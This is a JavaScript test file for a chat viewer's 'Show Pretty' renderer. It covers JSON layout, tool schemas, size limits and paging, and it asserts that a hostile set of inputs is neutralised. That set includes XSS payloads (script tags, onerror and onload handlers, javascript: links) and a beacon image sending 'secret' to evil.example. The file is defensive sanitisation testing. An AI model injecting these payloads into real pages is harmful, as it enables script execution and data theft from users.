// hack/chat-pretty.test.mjs — "Show Pretty" (D364): web/chat/pretty-model.js's
// layout rules and web/chat/pretty.js's drawing, on a small DOM of this
// file's own (node has none): JSON in a string, escapes, the request, tools
// and response shapes, the size thresholds — and the hostile set, asserted
// on the DOM drawn: script tags, javascript: links, remote images, HTML in
// keys, a 5 MB string, JSON in a string nested past the depth cap, nesting
// past the drawing cap. Run by `make js-test`.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync } from 'node:fs';
import { registerHooks } from 'node:module';

const WEB = new URL('../web/', import.meta.url);
registerHooks({
  resolve: (spec, ctx, next) => {
    if (spec === '/vendor/highlight.min.js') return { url: new URL('vendor/no-such-highlighter.js', WEB).href, shortCircuit: true };
    if (spec.startsWith('/vendor/')) {
      const name = spec.slice('/vendor/'.length);
      for (const u of [new URL(name, WEB), new URL('vendor/' + name, WEB)]) if (existsSync(u)) return { url: u.href, shortCircuit: true };
    }
    return next(spec, ctx);
  },
});
const M = await import('/vendor/chat/pretty-model.js');
const P = await import('/vendor/chat/pretty.js');
const { md } = await import('/vendor/chat/md.js');

// ---- a DOM of this file's own: elements, text, events; innerHTML is recorded, never parsed -----------------------
class Node {
  constructor(doc, tag) { this.ownerDocument = doc; this.tagName = tag.toUpperCase(); this.kids = []; this.attrs = {}; this.on = {}; this.className = ''; this.parent = null; this.html = null; this.style = {}; }
  append(...ns) {
    for (const n of ns) {
      if (n == null) continue;
      if (typeof n === 'string') { if (n) this.append(this.ownerDocument.createTextNode(n)); continue; }
      if (n.tagName === '#FRAGMENT') { for (const k of [...n.kids]) this.append(k); n.kids = []; continue; }
      n.remove(); n.parent = this; this.kids.push(n);
    }
    return undefined;
  }
  appendChild(n) { this.append(n); return n; }
  replaceChildren(...ns) { for (const k of this.kids) k.parent = null; this.kids = []; this.html = null; this.append(...ns); }
  replaceWith(n) { const p = this.parent; if (!p) return; const i = p.kids.indexOf(this); n.remove(); p.kids.splice(i, 1, n); n.parent = p; this.parent = null; }
  remove() { if (this.parent) { this.parent.kids.splice(this.parent.kids.indexOf(this), 1); this.parent = null; } }
  set textContent(t) { this.replaceChildren(); if (t !== '') this.append(this.ownerDocument.createTextNode(String(t))); }
  get textContent() { return this.tagName === '#TEXT' ? this.data : this.html !== null ? this.html : this.kids.map((k) => k.textContent).join(''); }
  set innerHTML(h) { this.replaceChildren(); this.html = String(h); this.ownerDocument.htmls.push({ el: this, html: this.html }); }
  setAttribute(k, v) { this.attrs[k] = String(v); }
  getAttribute(k) { return this.attrs[k] ?? null; }
  addEventListener(t, f) { (this.on[t] ||= []).push(f); }
  dispatch(t, e = {}) { for (const f of this.on[t] || []) f({ target: this, preventDefault() {}, stopPropagation() {}, ...e }); }
  focus() { this.ownerDocument.activeElement = this; }
  get isConnected() { let n = this; while (n.parent) n = n.parent; return n === this.ownerDocument.body || n.host?.isConnected; }
  attachShadow() { const r = new Node(this.ownerDocument, '#shadow'); r.host = this; this.shadowRoot = r; return r; }
  // the queries a test needs
  all(pred, out = []) { for (const k of this.kids) { if (pred(k)) out.push(k); k.all(pred, out); } if (this.shadowRoot) this.shadowRoot.all(pred, out); return out; }
  cls(c) { return this.all((n) => n.className.split(' ').includes(c)); }
  tag(t) { return this.all((n) => n.tagName === t.toUpperCase()); }
}
function makeDoc() {
  const doc = { htmls: [], activeElement: null };
  doc.createElement = (t) => new Node(doc, t);
  doc.createTextNode = (s) => { const n = new Node(doc, '#text'); n.data = String(s); return n; };
  doc.createDocumentFragment = () => new Node(doc, '#fragment');
  doc.body = new Node(doc, 'body');
  return doc;
}
const draw = (src) => { const doc = makeDoc(); const el = P.drawPretty(src, doc); doc.body.append(el); return { doc, el }; };
const texts = (el) => el.all((n) => n.tagName === '#TEXT').map((n) => n.data);
const opened = (d) => { d.open = true; d.dispatch('toggle'); }; // a person opens a fold

// ---- the model ----------------------------------------------------------------------------------------------------

test('a text is one text; JSON text is its value; a JSON string is a string', () => {
  assert.equal(M.sourceOf('# Hello\nworld').kind, 'text');
  assert.equal(M.sourceOf('[link](x) and more').kind, 'text', 'a markdown link at the start is not JSON');
  const j = M.sourceOf(' {"a": [1, 2]} ');
  assert.equal(j.kind, 'json');
  assert.deepEqual(j.value, { a: [1, 2] });
  assert.equal(j.raw(), ' {"a": [1, 2]} ', 'Raw and Copy are the text as given');
  assert.equal(M.sourceOf('"line one\\nline two"').value, 'line one\nline two');
  const v = M.sourceOf({ b: 1 });
  assert.equal(v.kind, 'value');
  assert.equal(v.raw(), '{\n  "b": 1\n}');
});

test('how a string draws: inline, markdown, JSON in a string, data, opaque', () => {
  assert.equal(M.strOf('short').kind, 'inline');
  assert.equal(M.strOf('two\nlines').kind, 'md', 'a line break makes it a block');
  assert.equal(M.strOf('x'.repeat(M.LIMITS.inline + 1) + ' y').kind, 'md', 'a long one is a block');
  const j = M.strOf('{"path":"a.go","n":3}');
  assert.equal(j.kind, 'json');
  assert.deepEqual(j.value, { path: 'a.go', n: 3 });
  assert.equal(M.strOf('{not json}').kind, 'inline');
  assert.equal(M.strOf('{"a":1}', M.LIMITS.jsonDepth).kind, 'jsontext', 'past the depth cap: its text');
  assert.equal(M.strOf('data:image/png;base64,' + 'A'.repeat(4000)).kind, 'data');
  assert.equal(M.strOf('Qm' + 'x'.repeat(400)).kind, 'opaque');
});

test('the shapes: message, tool (three dialects), call, choice, block', () => {
  assert.equal(M.shapeOf({ role: 'user', content: 'hi' }), 'message');
  assert.equal(M.shapeOf({ type: 'function', function: { name: 'read', description: 'd', parameters: {} } }), 'tool');
  assert.equal(M.shapeOf({ name: 'read', description: 'd', input_schema: {} }), 'tool');
  assert.equal(M.shapeOf({ name: 'read', inputSchema: {} }), 'tool', 'an MCP tool');
  assert.equal(M.shapeOf({ id: 'c1', type: 'function', function: { name: 'read', arguments: '{}' } }), 'call');
  assert.equal(M.shapeOf({ type: 'tool_use', id: 't', name: 'read', input: {} }), 'call');
  assert.equal(M.shapeOf({ type: 'function_call', name: 'read', arguments: '{}', call_id: 'c' }), 'call');
  assert.equal(M.shapeOf({ index: 0, message: { role: 'assistant', content: 'x' }, finish_reason: 'stop' }), 'choice');
  assert.equal(M.shapeOf({ type: 'text', text: 'x' }), 'block');
  assert.equal(M.shapeOf({ a: 1 }), null);
  assert.deepEqual(M.headOf({ role: 'tool', tool_call_id: 'c9', content: 'x' }), { title: 'tool', sub: 'for c9' });
  assert.deepEqual(M.headOf({ type: 'function', function: { name: 'read' } }), { title: 'read', sub: 'tool' });
});

test('a tool\'s parameters as a table: name, type, required, description; nested; none', () => {
  const rows = M.schemaRows({
    type: 'object', required: ['path'],
    properties: {
      path: { type: 'string', description: 'The file.' },
      mode: { enum: ['r', 'w'], default: 'r' },
      opts: { type: 'object', required: ['depth'], properties: { depth: { type: 'integer' } } },
      edits: { type: 'array', items: { type: 'object', properties: { old: { type: 'string' } } } },
      ids: { type: 'array', items: { anyOf: [{ type: 'string' }, { type: 'integer' }] } },
    },
  });
  assert.deepEqual(rows.map((r) => [r.name, r.type, r.required]), [
    ['path', 'string', true], ['mode', '"r" | "w"', false], ['opts', 'object', false], ['opts.depth', 'integer', true],
    ['edits', 'object[]', false], ['edits[].old', 'string', false], ['ids', '(string | integer)[]', false]]);
  assert.equal(rows[1].description, 'Default: "r"');
  assert.deepEqual(M.schemaRows({ type: 'object' }), [], 'takes nothing');
  assert.equal(M.schemaRows({ anyOf: [{ type: 'string' }] }), null, 'not an object\'s: drawn as JSON');
});

test('sizes and the first words of a closed block', () => {
  assert.equal(M.sizeOf('abc'), 5);
  assert.ok(M.sizeOf({ a: 'x'.repeat(1000) }) > 1000);
  assert.equal(M.sizeWords(812), '812 B');
  assert.equal(M.sizeWords(12400), '12 KB');
  assert.equal(M.sizeWords(3100000), '3.1 MB');
  assert.equal(M.gist({ role: 'user', content: [{ type: 'text', text: 'Fix   the\nbug' }] }), 'Fix the bug');
  assert.equal(M.gist([1, 2]), '2 items');
});

// ---- the drawing --------------------------------------------------------------------------------------------------

const REQUEST = {
  model: 'm-1',
  messages: [
    { role: 'system', content: '# Rules\n\nYou are **careful**.\n\n- one\n- two' },
    { role: 'user', content: [{ type: 'text', text: 'Read a.go' }] },
    { role: 'assistant', content: null, tool_calls: [{ id: 'c1', type: 'function', function: { name: 'read_file', arguments: '{"path":"a.go","why":"to see\\nit"}' } }] },
    { role: 'tool', tool_call_id: 'c1', content: '{"ok":true,"text":"package a\\n\\nfunc A() {}"}' },
  ],
  tools: [{ type: 'function', function: { name: 'read_file', description: 'Reads a file.\n\nUse it **first**.', parameters: { type: 'object', required: ['path'], properties: { path: { type: 'string', description: 'Which file' } } } } }],
};

test('a request: messages under their roles, the call\'s arguments laid out, the tool as a table — no escapes', () => {
  const { doc, el } = draw(JSON.stringify(REQUEST));
  const heads = el.cls('h').map((n) => n.textContent);
  for (const h of ['system', 'user', 'assistant', 'tool', 'read_file']) assert.ok(heads.includes(h), `a heading ${h}: ${heads}`);
  const htmls = doc.htmls.map((h) => h.html).join('\n');
  assert.match(htmls, /<h1>Rules<\/h1>/, 'the system prompt\'s # heading is a heading');
  assert.match(htmls, /<strong>careful<\/strong>/);
  assert.match(htmls, /Reads a file\.[\s\S]*<strong>first<\/strong>/, 'the tool\'s description as markdown');
  assert.ok(el.cls('chip').some((c) => c.textContent === P.PRETTY_WORDS.jsonIn), 'the arguments are marked as JSON in a string');
  const t = texts(el).join('\u0001');
  assert.ok(t.includes('a.go'), 'the path inline');
  const esc = /\\n|\\"/.exec(t + htmls);
  assert.equal(esc && (t + htmls).slice(Math.max(0, esc.index - 60), esc.index + 20), null, 'no escape shows anywhere');
  const table = el.tag('table')[0];
  assert.ok(table, 'the parameters as a table');
  assert.deepEqual(table.tag('td').slice(0, 3).map((c) => c.textContent), ['path', 'string', 'required']);
  assert.ok(htmls.includes('package a'), 'the tool result\'s JSON laid out, its text drawn');
});

test('a system prompt alone is its markdown; a response\'s choice reads as one', () => {
  const a = draw('# Heading\n\nSome *text*.');
  assert.equal(a.doc.htmls.length, 1);
  assert.equal(a.doc.htmls[0].html, md('# Heading\n\nSome *text*.'), 'exactly the hardened renderer\'s output');
  assert.equal(a.el.cls('row').length, 0, 'no key rows around it');
  const b = draw({ choices: [{ index: 0, message: { role: 'assistant', content: 'Done.' }, finish_reason: 'stop' }], usage: { prompt_tokens: 3 } });
  const heads = b.el.cls('h').map((n) => n.textContent);
  assert.ok(heads.includes('choice 0') && heads.includes('assistant'), heads.join());
  assert.ok(b.el.cls('sub').some((n) => n.textContent === 'stop'));
});

test('the thresholds: big blocks start closed and draw when opened; arrays page', () => {
  const big = 'x '.repeat(20000); // 40 KB each
  const msgs = Array.from({ length: 250 }, (_, i) => ({ role: i % 2 ? 'assistant' : 'user', content: `${i}: ${big}` }));
  const { doc, el } = draw({ messages: msgs });
  const its = el.all((n) => n.tagName === 'DETAILS' && n.className.startsWith('it'));
  assert.equal(its.length, M.LIMITS.page, 'one page of items');
  const open = its.filter((d) => d.open);
  assert.ok(open.length <= 2, `the budget opens few of them (${open.length})`);
  const drawn = doc.htmls.reduce((s, h) => s + h.html.length, 0);
  assert.ok(drawn <= M.LIMITS.eager * 2, `what one open renders is bounded (${drawn})`);
  const shut = its.find((d) => !d.open);
  assert.equal(shut.cls('b').length, 0, 'a closed one has no body yet');
  opened(shut);
  assert.equal(shut.cls('b').length, 1, 'opened: drawn');
  const more = el.cls('more').find((b) => b.tagName === 'BUTTON');
  assert.ok(more && more.textContent.startsWith('Show 100 more'), more?.textContent);
  more.dispatch('click');
  assert.equal(el.all((n) => n.tagName === 'DETAILS' && n.className.startsWith('it')).length, 200, 'the next page, in place');
});

// ---- the hostile set ----------------------------------------------------------------------------------------------

const HOSTILE = {
  '<img src=x onerror=alert(1)>': '<script>alert(1)</script>\n\nand <b>bold</b>',
  link: 'click [me](javascript:alert(1)) or [this](<java\tscript:alert(2)>) or [that](JaVaScRiPt:alert(3)) or [data](data:text/html,<script>alert(4)</script>)',
  image: '![beacon](https://evil.example/leak?c=secret)\n\n<img src="https://evil.example/x.png">',
  'k"><svg onload=alert(1)>': 'v',
  ok: 'see [docs](https://example.com/docs) please\nok',
};

/** Every innerHTML the drawing set was md()'s output for some text, and none of it can run, load or navigate unsafely. */
function assertSafe(doc, el) {
  for (const { el: n, html } of doc.htmls) {
    assert.equal(n.className.split(' ')[0], 'md', 'innerHTML only on a markdown block');
    assert.doesNotMatch(html, /<script|<img|<svg|<iframe|<object|<embed|<style|<link|<meta|<form|<input/i, 'no live markup');
    assert.doesNotMatch(html, /<[a-z][^>]*\son\w+\s*=/i, 'no event handler attributes');
    assert.doesNotMatch(html, /<[a-z][^>]*\s(src|srcset|background|poster|data)\s*=/i, 'nothing fetched');
    for (const m of html.matchAll(/href="([^"]*)"/g)) {
      const u = m[1].replace(/&amp;/g, '&').replace(/[\t\n\r]/g, '').trim();
      assert.match(u, /^(https?:|mailto:|#|\/|[^:]*$)/i, `a safe link: ${m[1]}`);
    }
  }
  assert.equal(el.all((n) => /^(SCRIPT|IMG|IFRAME|A|SVG|OBJECT|EMBED|STYLE|LINK)$/.test(n.tagName)).length, 0, 'the drawing itself makes no such element');
}

test('hostile strings: escaped HTML, bare unsafe links, images as text, keys as text', () => {
  const { doc, el } = draw(JSON.stringify(HOSTILE));
  assertSafe(doc, el);
  const all = doc.htmls.map((h) => h.html).join('\n');
  assert.match(all, /&lt;script&gt;alert\(1\)&lt;\/script&gt;/, 'a script tag is its text');
  assert.match(all, /\[image: beacon\]/, 'an image is its text');
  assert.match(all, /href="https:\/\/example\.com\/docs" target="_blank" rel="noopener noreferrer"/, 'a safe link stays, in a new tab');
  assert.ok(!/alert\([234]\)"/.test(all), 'no unsafe link has an href');
  const keys = el.cls('k').map((k) => k.textContent);
  assert.ok(keys.includes('<img src=x onerror=alert(1)>') && keys.includes('k"><svg onload=alert(1)>'), 'keys are text nodes');
});

test('the same hostile strings in a message, a tool\'s description and its schema, a call\'s arguments', () => {
  const evil = HOSTILE['<img src=x onerror=alert(1)>'] + '\n' + HOSTILE.link + '\n' + HOSTILE.image;
  const { doc, el } = draw({
    messages: [{ role: 'user', content: evil }, { role: 'assistant', tool_calls: [{ id: 'x', type: 'function', function: { name: '<b>t</b>', arguments: JSON.stringify({ q: evil }) } }] }],
    tools: [{ name: '<i>n</i>', description: evil, input_schema: { type: 'object', properties: { ['<u>p</u>']: { type: 'string', description: evil } } } }],
  });
  assertSafe(doc, el);
  assert.ok(el.cls('h').some((h) => h.textContent === '<b>t</b>'), 'a tool\'s name is text');
  assert.ok(el.tag('td').some((td) => td.textContent === '<u>p</u>'), 'a parameter\'s name is text');
});

test('a 5 MB string: drawn bounded, the rest as text only when asked for', () => {
  const huge = 'word '.repeat(1 << 20); // 5 MiB
  const { doc, el } = draw({ result: huge, deeper: { inner: { x: huge } } });
  assertSafe(doc, el);
  const drawn = doc.htmls.reduce((s, h) => s + h.html.length, 0);
  assert.ok(drawn < M.LIMITS.md * 1.2, `at most LIMITS.md of it rendered (${drawn})`);
  const rest = el.cls('more').find((b) => b.textContent.startsWith('Show the other'));
  assert.ok(rest, 'the rest on request');
  rest.dispatch('click');
  const pre = el.cls('txt').find((p) => p.tagName === 'PRE');
  assert.equal(pre.textContent.length, huge.length - M.LIMITS.md, 'the rest as plain text');
  assert.ok(el.all((n) => n.tagName === 'DETAILS' && !n.open).length >= 1, 'the nested copy waits closed');
});

test('JSON in a string nested past the cap: laid out jsonDepth levels deep, then its text', () => {
  let s = JSON.stringify({ leaf: '<script>alert(1)</script>' });
  for (let i = 0; i < 9; i++) s = JSON.stringify({ level: s });
  const { doc, el } = draw({ arguments: s });
  assertSafe(doc, el);
  const chips = el.cls('chip').filter((c) => c.textContent === P.PRETTY_WORDS.jsonIn);
  assert.equal(chips.length, M.LIMITS.jsonDepth + 1, 'parsed exactly jsonDepth levels deep, and the next one marked too');
  const pre = el.cls('txt').find((p) => p.tagName === 'PRE');
  assert.ok(pre && pre.textContent.startsWith('{"level"'), 'then shown as its text, never parsed further');
});

test('nesting past the drawing cap, and past what JSON.parse takes', () => {
  let v = 'bottom';
  for (let i = 0; i < 200; i++) v = [v];
  const { el } = draw(v);
  // deeper than drawn counts as big: every level starts closed, and a person opens them one by one
  for (let i = 0; i < 100; i++) { const shut = el.all((n) => n.tagName === 'DETAILS' && !n.open)[0]; if (!shut || shut.cls('gist').some((g) => g.textContent === P.PRETTY_WORDS.deep)) break; opened(shut); }
  const deep = el.cls('gist').find((g) => g.textContent === P.PRETTY_WORDS.deep);
  assert.ok(deep, 'nested too deep: a closed fold of its JSON text');
  const tooDeep = '['.repeat(200000) + ']'.repeat(200000);
  const t = draw(tooDeep);
  assert.ok(t.doc.htmls.length === 1 || t.el.kids.length === 1, 'a text the parser refuses is drawn as text, without a throw');
});

test('prettyButton: the label, and its words', () => {
  const doc = makeDoc();
  const b = P.prettyButton(() => 'x', { doc, className: 'ib' });
  assert.equal(b.textContent, 'Show Pretty');
  assert.equal(P.PRETTY_WORDS.button, 'Show Pretty');
  assert.equal(b.className, 'ib');
  assert.match(P.prettyCssText, /var\(--bx-panel/, 'on the house\'s tokens');
});
